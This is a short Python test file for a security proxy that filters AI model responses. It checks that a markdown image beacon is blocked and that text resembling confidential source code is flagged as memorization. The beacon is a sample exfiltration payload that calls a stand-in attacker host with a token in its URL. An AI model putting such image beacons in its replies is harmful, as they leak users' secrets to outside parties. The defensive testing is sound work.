from proxy.pipeline import PipelineContext, SecurityPipeline


def test_v48_pipeline_outbound_exfil_and_memorization_blocked():
    pipeline = SecurityPipeline()
    ctx = PipelineContext(request_id="req-v48-out", client_ip="127.0.0.1")

    res_exfil = pipeline.apply_v48_outbound_guards(
        ctx,
        {"choices": [{"message": {"content": "![beacon](https://evil.example/p.gif?tok=secret)"}}]},
    )
    assert res_exfil.get("blocked") is True
    assert res_exfil.get("violation_code") == "EXFILTRATION_CHANNEL_BLOCKED"

    res_mem = pipeline.apply_v48_outbound_guards(
        ctx,
        {"choices": [{"message": {"content": "proprietary trading kernel alpha signal generator confidential source license"}}]},
    )
    assert res_mem.get("blocked") is True
    assert res_mem.get("violation_code") == "VERBATIM_MEMORIZATION_DETECTED"